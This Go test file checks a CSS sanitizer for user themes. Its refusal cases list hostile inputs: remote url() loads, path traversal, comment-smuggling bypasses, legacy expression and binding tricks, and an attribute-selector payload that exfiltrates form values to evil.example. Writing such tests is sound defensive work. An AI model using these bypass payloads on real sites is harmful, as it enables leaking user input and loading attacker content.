package themes

import (
	"errors"
	"strings"
	"testing"
)

func hasFiles(p string) bool {
	return p == "bg.webp" || p == "img/a.png" || p == "f.woff2"
}

func TestCheckCSSAccepts(t *testing.T) {
	for _, css := range []string{
		`.board{gap:4px}`,
		`.a{background:url(bg.webp)}`,
		`.a{background:url("img/a.png")}`,
		`.a{background:url( 'bg.webp' )}`,
		`@font-face{src:url(f.woff2) format("woff2")}`,
		`.a::after{content:"a"}`,
		`html{scroll-behavior:smooth;overscroll-behavior:none}`,
		`.a{background:image-set(url(bg.webp) 1x)}`,
		`.a{background:image-set("bg.webp" type("image/webp") 1x, url(bg.webp) 2dppx)}`,
		`.a{background:image-set(linear-gradient(red, blue) 1x)}`,
		"/* a plain comment */ .a{gap:1px}",
		".a::after{content:\"\u2192\"}",
	} {
		if err := CheckCSS([]byte(css), hasFiles); err != nil {
			t.Errorf("%q refused: %v", css, err)
		}
	}
}

func TestCheckCSSRefuses(t *testing.T) {
	// css -> expected line of the error
	cases := []struct {
		css  string
		line int
	}{
		{`@import "x.css";`, 1},
		{`@IMPORT url(x);`, 1},
		{`@import"x.css";`, 1},
		{".a{}\n.a{background:u\\rl(http://x)}", 2},
		{`.a{background:url(http://x/a.png)}`, 1},
		{`.a{background:URL(HTTP://x/a.png)}`, 1},
		{`.a{background:url(//x/a.png)}`, 1},
		{`.a{background:url(/etc/a.png)}`, 1},
		{`.a{background:url(../a.png)}`, 1},
		{`.a{background:url(missing.png)}`, 1},
		{`.a{background:url(bg.webp?x=1)}`, 1},
		{`.a{background:url(bg.webp#x)}`, 1},
		{`.a{background:url(data:image/png;base64,AAA)}`, 1},
		{`.a{background:image-set("https://x/a.png" 1x)}`, 1},
		{`.a{background:-webkit-image-set(url(https://x) 1x)}`, 1},
		{`.a{background:src("https://x")}`, 1},
		{`.a{background:image("https://x")}`, 1},
		{`.a{width: expression(1)}`, 1},
		{`.a{width: EXPRESSION(1)}`, 1},
		{`.a{behavior: url(x.htc)}`, 1},
		{`.a{-moz-binding: url(x)}`, 1},
		{"\n/* open", 2},
		{".a{content:\"/*\";background:url(http://x);content:\"*/\"}", 1},
		{".a{background:url(\n  http://x\n)}", 1},
		// regressions from review
		{`input[value^="a"]{--u:"https://evil.example/a"} input{background-image:image-set(var(--u) 1x)}`, 1},
		{`.a{background:url(var(--u))}`, 1},
		{"\n.a{background:url(ok.png/*)}\n.b{background:url(https://evil.example/x)}\n.c{x:y*/)}", 2},
		{".\u023a\u023a\u023a\u023a\u023a\u023a\u023a\u023a\u023a\u023a\u023a\u023a\u023a\u023a\u023a\u023a\u023a\u023a\u023a\u023a\u023a{}\n.a{background:url(https://evil.example/ok.png)}", 2},
		{`.a{background:url(" //evil.example/x.png")}`, 1},
		{"\n.a{background:url(\"\t//evil.example/x.png\")}", 2},
		{`.a{background:url(%2e%2e/api/x)}`, 1},
		{`.a{background:url(a//b.png)}`, 1},
		{`.a{background:url(./bg.webp)}`, 1},
		{`.a{background-image:image-set(/*)*/"https://evil.example/a.png" 1x)}`, 1},
		{`.a{background-image:-webkit-image-set(/*)*/"https://evil.example/a.png" 1x)}`, 1},
		{`.a{background-image:image-set(/*)*/var(--u) 1x)}`, 1},
		{`.a{background:src(/*"ok.png")*/"https://evil.example/a.png")}`, 1},
		{"@function --u() returns <string> { result: \"https://evil.example/a\"; }\n.fn{background-image:image-set(--u() 1x)}", 1},
		{"\n.fn{background-image:image-set(--u() 1x)}", 2},
		{`.a{width:calc(--u())}`, 1},
		{`.a{background:image-set(foo("bg.webp") 1x)}`, 1},
		{`.a{background:image-set("bg.webp" type("text/ht ml") 1x)}`, 1},
		{`.a{background:image-set(linear-gradient(url(bg.webp), red) 1x)}`, 1},
		{`.a{background:image-set(linear-gradient("x", red) 1x)}`, 1},
		{`.a{background:image-set(red 1x)}`, 1},
		{"\r\n\r\n.a{background:url(http://x)}", 3},
	}
	for _, c := range cases {
		err := CheckCSS([]byte(c.css), func(p string) bool { return true })
		if strings.Contains(c.css, "missing.png") {
			err = CheckCSS([]byte(c.css), hasFiles)
		}
		var ce *CSSError
		if !errors.As(err, &ce) {
			t.Errorf("%q not refused (err=%v)", c.css, err)
		} else if ce.Line != c.line {
			t.Errorf("%q: line %d, want %d (%v)", c.css, ce.Line, c.line, err)
		}
	}
}

func TestCheckCSSNoPanicOnNonASCII(t *testing.T) {
	css := strings.Repeat("\u023a", 50) + "src("
	if err := CheckCSS([]byte(css), hasFiles); err == nil {
		t.Error("accepted")
	}
}

func TestCheckCSSLineNumber(t *testing.T) {
	css := "/* a\nb */\n.a{gap:1px}\n\n.b{background:url(http://x)}"
	var ce *CSSError
	if err := CheckCSS([]byte(css), hasFiles); !errors.As(err, &ce) || ce.Line != 5 {
		t.Fatalf("want line 5, got %v", err)
	}
}

func TestCheckCSSSize(t *testing.T) {
	ok := []byte(strings.Repeat("a", MaxCSSSize))
	if err := CheckCSS(ok, hasFiles); err != nil {
		t.Errorf("exact limit refused: %v", err)
	}
	if err := CheckCSS(append(ok, ' '), hasFiles); err == nil {
		t.Error("over the limit accepted")
	}
}
